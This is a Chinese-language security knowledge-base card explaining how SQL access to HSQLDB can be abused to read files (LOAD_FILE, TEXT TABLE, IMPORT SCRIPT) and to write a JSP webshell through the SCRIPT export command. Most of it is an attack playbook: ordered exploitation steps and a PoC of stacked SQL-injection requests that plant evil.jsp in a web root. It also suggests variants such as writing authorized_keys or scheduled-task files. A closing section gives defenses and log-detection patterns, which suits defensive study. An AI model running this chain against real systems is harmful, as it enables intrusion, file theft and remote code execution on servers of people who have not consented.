---
id: web-java-component-hsqldb-load-file-import-script-webshell
title: HSQLDB 文件读写利用：LOAD_FILE/TEXT TABLE 读同目录文件、IMPORT SCRIPT 跨目录报错回读，SCRIPT 命令以 allowFull=true 导出脚本到任意路径写 JSP webshell
type: scenario
domain: web
path: web/java/component
technique: hsqldb-load-file-text-table-import-script-script-webshell
tags:
- java
- hsqldb
- sql
- file-read
- file-write
- webshell
- getsecurepath
- script-command
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V946
  verified_at: '2026-11-18T03:09:46+08:00'
  notes: 已对照原文与图19-23核对：getSecurePath(path,allowFull,includeRes) 的 DB_RES/DB_MEM/绝对路径/包含..校验与 fullPath=database.getPath()+'.properties' parent 拼接(图19/20)、TEXT TABLE SET SOURCE 读 data.script(图21)、backupInternal getSecurePath(destPath,allowFull:true,includeRes:false)(图22)、SCRIPT 导出 evil.jsp 执行输出 666665(图23)均一致。核验修正：利用步骤第2步 'CALL LOAD_FILE' 改为查询表达式/VALUES(LOAD_FILE(...))——原文与图 25/26 均以函数方式使用 LOAD_FILE，CALL 属存储过程/Java 静态方法语法。与既有 file-mode-script-hash-leak（file 模式 .script 落盘读哈希方向）为读写不同方向、非同一链；与 HSQLDB 注入卡为不同场景。原文未给受影响版本（仅称演示 2.5.1），未设。未复跑。
url: /docs/web/java/component/web-java-component-hsqldb-load-file-import-script-webshell/
draft: false
kb_aliases:
- HSQLDB 文件读取
- HSQLDB LOAD_FILE
- HSQLDB TEXT TABLE
- IMPORT SCRIPT 读文件
- HSQLDB SCRIPT 写文件
- HSQLDB 写 webshell
- getSecurePath allowFull
---

## 一句话结论

能在 HSQLDB 上执行 SQL 时，它自带多组文件读写原语：`LOAD_FILE` 与 `CREATE TEXT TABLE` + `SET TABLE ... SOURCE` 可读取数据库目录及其子目录下的文件（受 `getSecurePath` 的 `allowFull`/`propTextAllowFullPath` 限制、不能用 `..` 跳目录），`PERFORM IMPORT SCRIPT VERSIONING DATA FROM` 因内部 `allowFull` 为 true 可跨目录读取但内容以报错形式部分回显；而 `SCRIPT '任意路径'` 命令在 `backupInternal` 中调用 `getSecurePath(destPath, allowFull=true, includeRes=false)`，不受 allowFull 限制、也没有文件后缀限制——配合堆叠注入先 `CREATE TABLE`/`INSERT` 写入 JSP 代码、再 `SCRIPT 'webroot/evil.jsp'` 导出，即可在目标 Web 目录落地可执行 JSP webshell。

## 原理

- **getSecurePath 的校验模型**：HSQLDB 的 `Logger.getSecurePath(path, allowFull, includeRes)`（各版本位置略有差异）对路径做如下判断：res 数据库类型直接返回或拒绝；mem 数据库看 `propTextAllowFullPath`；绝对路径（以 `/`、`\` 开头或包含 `:`）与包含 `..` 的路径，需要 `allowFull || propTextAllowFullPath` 为 true，否则返回 null，调用方抛 `ACCESS_IS_DENIED`。普通相对路径则被拼到数据库文件所在目录（`new File(database.getPath() + ".properties").getAbsoluteFile().getParent()`）下——这是多数文件函数只能读/写数据库目录及子目录的根源。
- **读文件一：LOAD_FILE**：函数把第一个参数当文件名交给 `SessionData.getFile`/`createBlobFromFile`，内部 `getSecurePath(name, allowFull=false, includeRes=false)`；路径不符合则抛 `Access is denied: <name>`。可用于读取数据库目录内文件；失败时异常 message 恰好回显完整参数（另一用途见报错注入）。
- **读文件二：TEXT TABLE**：`CREATE TEXT TABLE TESTDATA(txt VARCHAR(255))` 后 `SET TABLE TESTDATA SOURCE 'data.script'`，HSQLDB 会把外部文件按文本表读取，`SELECT * FROM TESTDATA` 即可看到文件内容。同样经 `getSecurePath` 校验，`data.script` 这类相对路径被解析到数据库目录下，不能 `..` 跳目录。
- **读文件三：IMPORT SCRIPT**：`PERFORM IMPORT SCRIPT VERSIONING DATA FROM 'C:/windows/win.ini'` 导入数据库脚本；与上两个不同，它内部以 `allowFull=true` 调用，因此可跨目录读取，但内容以解析报错的形式部分回显（且只能读到一部分）——适合快速探测/带外确认文件存在与片段内容。
- **写文件：SCRIPT 命令**：`SCRIPT '<destPath>'` 把当前数据库完整脚本（含表结构、数据、用户与密码摘要）导出到指定路径。其内部 `Database.backupInternal` 调用 `getSecurePath(destPath, allowFull=true, includeRes=false)`——allowFull 硬编码为 true，所以**不受数据库目录限制、任意绝对路径可写、无后缀限制**。
- **写 webshell 链**：在可堆叠注入的场景下，依次执行：①`CREATE TABLE EVIL(txt VARCHAR(255))`；②`INSERT INTO EVIL VALUES('<%= 表达式 %>')`（JSP 代码片段会被 SCRIPT 以 SQL 文本形式写入文件）；③`SCRIPT '<web根目录>/evil.jsp'` 导出。访问 `evil.jsp` 时 JSP 片段被容器执行（实测 `<%=666666-1%>` 输出 666665）。`SCRIPT` 导出的文件中 SQL 语句与插入内容混合，JSP 引擎会忽略非 `<% %>` 外的文本、只执行标签内代码。
- **为什么成立**：`SCRIPT` 的 allowFull=true 是为"用户指定备份路径"设计的正常功能，HSQLDB 认为执行 SQL 的用户是可信管理员（SQL 层还有 checkAdmin 等权限检查，但注入点通常以管理员连接运行，例如默认 `sa` 空口令）。

## 触发条件

- 能对 HSQLDB 执行任意 SQL（SQL 注入、可控 JDBC URL/初始化 SQL、可直接访问的 HSQLDB HTTP/WebServer 或原生端口）。
- 数据库连接用户有管理员权限（默认 `sa`/空口令常见；`SCRIPT`、`SET TABLE` 等需要 admin）。
- 文件写目标路径对数据库进程可写（Java 进程通常可写部署目录/临时目录）；写 webshell 需要知道 Web 根路径（可从报错、配置或常见路径推断）。
- 读文件受 allowFull 限制；跨目录读仅 IMPORT SCRIPT 可用且回显不完整。

## 利用步骤

1. **确认 SQL 执行与权限**：`CALL "java.lang.System.getProperty"('user.dir')` 之类确认 admin 与工作目录；`SELECT * FROM INFORMATION_SCHEMA.SYSTEM_USERS` 查账号。
2. **读同目录文件**：作为查询表达式调用 `LOAD_FILE('data.script')`（如 `VALUES(LOAD_FILE('data.script'))` 或注入点 `and load_file('data.script')!=null`），或建 TEXT TABLE 后 `SET TABLE ... SOURCE '<file>'` 再 SELECT；探测数据库目录内配置/日志。
3. **跨目录读**：`PERFORM IMPORT SCRIPT VERSIONING DATA FROM '<绝对路径>'`，从报错回显中读取片段（如 win.ini、passwd 前若干行）。
4. **写 JSP webshell（堆叠）**：依次提交 `CREATE TABLE EVIL(txt VARCHAR(255))`、`INSERT INTO EVIL VALUES('<% ... %>')`（可先插入 `<%=666666-1%>` 验证）、`SCRIPT '<webroot>/evil.jsp'`。
5. **验证执行**：访问 `http://target/evil.jsp`，确认 JSP 表达式被容器执行；随后可替换为完整 webshell 代码重新导出。

## PoC

```http
# 读同目录文件（LOAD_FILE）
GET /query?keyword=test' and load_file('data.script')!=null--! HTTP/1.1

# TEXT TABLE 读文件
CREATE TEXT TABLE TESTDATA(txt VARCHAR(255));
SET TABLE TESTDATA SOURCE 'data.script';
SELECT * FROM "PUBLIC"."TESTDATA";

# 跨目录读（报错回显，片段）
PERFORM IMPORT SCRIPT VERSIONING DATA FROM 'C:/windows/win.ini'

# 写 webshell（堆叠注入）
GET /query?keyword=test';CREATE TABLE EVIL(txt VARCHAR(255));-- HTTP/1.1
GET /query?keyword=test';insert into EVIL values('<%=666666-1%>');-- HTTP/1.1
GET /query?keyword=test';SCRIPT 'E:/source/java/hsqltest/target/hsqltest/evil.jsp';-- HTTP/1.1

# 访问
GET /evil.jsp  ->  输出 666665
```

说明：`SCRIPT` 的内部调用为 `getSecurePath(destPath, allowFull=true, includeRes=false)`，这是它能任意路径写文件的原因；读文件类函数为 `allowFull=false`，普通相对路径被限制在数据库目录下。PoC 未在本机复跑。

## 变体与关联

- **变体（写其他文件类型）**：SCRIPT 无后缀限制，可写 `.jsp`、`.js`、计划任务脚本、`authorized_keys`（若路径与内容适配）、覆盖配置文件等；数据库脚本内容中可夹带任意文本。
- **变体（读文件的其他入口）**：`LOAD_FILE` 也支持读取 URL（原文提到主要用于读取文件和请求 URL），可配合 SSRF。
- **关联**：[[web-java-component-hsqldb-file-mode-script-hash-leak]]（file 模式落盘 .script 泄露口令哈希，本卡是其写入方向的利用）、[[web-generic-sqli-hsqldb-error-union-decode-time-stacked]]（HSQLDB 注入与堆叠前提）、[[web-java-component-hsqldb-call-static-method-rce]]（同一 SQL 执行前提下的方法调用 RCE）。
- **边界**：非 admin 用户无法执行 SCRIPT/SET TABLE；目标目录不可写、Web 根与数据库进程不在同一文件系统时写 webshell 不成立；LDAP/其他注入防护不涉及本链。

## 检测与防御

- **防御**：HSQLDB 不对外暴露 HTTP/原生端口；数据库连接使用强口令非 admin 业务账号；`sql.restrict_exec=true` 禁堆叠；Web 根目录与数据库进程隔离/只读。
- **检测**：SQL 日志中出现 `SCRIPT '`、`LOAD_FILE(`、`SET TABLE ... SOURCE`、`PERFORM IMPORT SCRIPT`、`CREATE TEXT TABLE`；Web 目录突然出现由数据库进程写出的新文件；访问 `*.jsp` 时返回内容含 `SET DATABASE`/`CREATE USER` 等数据库脚本特征即为 webshell 落地信号。
